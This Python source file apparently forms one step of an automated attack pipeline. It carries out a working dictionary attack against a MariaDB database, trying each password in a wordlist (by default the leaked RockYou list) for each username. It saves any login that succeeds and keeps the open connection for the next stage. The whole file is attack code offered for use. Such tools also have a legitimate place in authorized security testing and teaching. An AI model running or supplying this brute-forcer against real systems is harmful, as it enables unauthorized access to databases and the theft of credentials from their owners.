from pathlib import Path
import mariadb
from .statestructure import StateDict
from conf import DEFAULT_DB_HOST, DEFAULT_DB_PORT, DEFAULT_DB_NAME, ROCKYOU_PWDS_PATH

def dictionary_candidates(path):
    """
    Returns passwords from a wordfile defined by path, one line per call
    """

    # Open wordlist file and iterate over each line
    source = Path(path)
    with source.open("r", encoding="utf-8") as handle:
        for line in handle:
            # Strip lines of whitespaces
            candidate = line.strip()
            if candidate and len(candidate) <= 32:
                yield candidate

def dictionary_node(state: StateDict) -> StateDict:
    """
    Perform a dictionary attack on the database,
    using passwords from a wordlist read by dictionary_candidates
    """

    try:
        # For each given username:
        for user in state.get("users", []):
            # Tries to connect with each password from the wordlist
            #   (see dictionary_candidates)
            for candidate in dictionary_candidates(state.get("path", ROCKYOU_PWDS_PATH)):

                # Prints candidates per attempt if verbose mode
                if state.get("verbose"):
                    print(f"testing: {user}, {candidate}")
                    
                try:
                    # Attempts to connect to the db
                    connection = mariadb.connect(
                        user=user,
                        password=candidate,
                        host=state.get("db_host", DEFAULT_DB_HOST),
                        port=state.get("db_port", DEFAULT_DB_PORT),
                        database=state.get("db_name", DEFAULT_DB_NAME)
                    )

                    # If the connection is successful, that is
                    #   a matching username/password pair was found,
                    #   save the credentials found
                    #   and save the connection to state.
                    # Yes, subsequent successes will overwrite the
                    #   connection, but what matters for next node
                    #   is that any connection is active.
                    if type(connection) == mariadb.connections.Connection:
                        state["credentials_found"] += [(user, candidate)]
                        state["connection"] = connection
                        break
                
                # Ignores mariadb errors, as this is the result
                #   of the failed login attempts. 
                except mariadb.Error:
                    state["failed_attempts"] += [(user, candidate)]
                    pass
        
        # If no credentials were found, direct to failure state       
        if not state["credentials_found"]:
            raise Exception("No valid credentials found.")

    except Exception as e:
        state["err"] = e
        state["ok"] = False
    
    return state
